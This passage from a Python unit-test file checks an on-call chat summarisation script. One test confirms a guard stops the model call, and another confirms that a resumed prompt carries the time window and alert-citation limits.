                         Mock(side_effect=AssertionError("target 不应在守卫前解析"))),
            patch.object(ai, "ahw", None),
            patch.object(ai.core, "log", Mock()),
        ]
        for p in patches:
            p.start()
        try:
            with patch.object(ai, "run_doubao") as run_doubao, \
                 patch.object(sys, "argv", ["oncall_ai_summary.py"]):
                rc = ai.main()
        finally:
            for p in reversed(patches):
                p.stop()
        self.assertEqual(rc, 13)
        run_doubao.assert_not_called()


class ContinuePromptBoundaryTests(ModelConfigFixture, unittest.TestCase):
    """超时续写复用既有会话（--resume 保留），但提示词必须带上本轮窗口与告警引用边界。"""

    def test_resume_prompt_carries_window_and_alert_boundary(self):
        fixed_t0 = 1_700_000_000.0
        captured = {}

        def fake_run(cmd, timeout, key):
            captured["cmd"] = list(cmd)
            return types.SimpleNamespace(returncode=0, stdout="plain 结论。", stderr="")

        args = argparse.Namespace(
            model="M", dry_run=False, no_session=True, no_ocr=True, limit=0,
            since=None, page_size=50, task_key=None, raw=False, timeout=30)
        accepted = ai.ahw.ReferenceResult(accepted=[{"message_id": "om_acc1"}], rejected=[])
        patches = [
            patch.object(ai, "load_stage2_messages", return_value=[]),
            patch.object(ai.core, "fetch_chat_messages", return_value=[]),
            patch.object(ai, "render_chat", return_value="聊天记录"),
            patch.object(ai, "load_sessions", return_value={}),
            patch.object(ai, "session_state", return_value=("sid1", True)),
            patch.object(ai, "run_doubao", side_effect=fake_run),
            patch.object(ai.core, "ONCALL_DIR", str(self.root)),
            patch.object(ai.core, "log", Mock()),
            patch.object(ai, "_fetch_alert_references",
                         return_value=("告警段落 om_acc1", accepted)),
        ]
        for p in patches:
            p.start()
        old_history = ai.history_mod
        ai.history_mod = None
        try:
            rc = ai.analyze(args, fixed_t0, Mock(), "oc_x", "值班号", "key",
                            {"ticket_no": "IT-1"})
        finally:
            ai.history_mod = old_history
            for p in reversed(patches):
                p.stop()
        self.assertEqual(rc, 0)
        cmd = captured["cmd"]
        self.assertIn("--resume", cmd)
        prompt = cmd[cmd.index("-p") + 1]
        import datetime as _dt
        now_str = _dt.datetime.fromtimestamp(fixed_t0).strftime("%Y-%m-%d %H:%M")
        self.assertIn(now_str, prompt)
        self.assertIn("滚动 3 天", prompt)
        self.assertIn("告警只能引用本轮已提供", prompt)


def types_run(rc, stdout, stderr):
    return types.SimpleNamespace(returncode=rc, stdout=stdout, stderr=stderr)
if __name__ == "__main__":
    unittest.main()
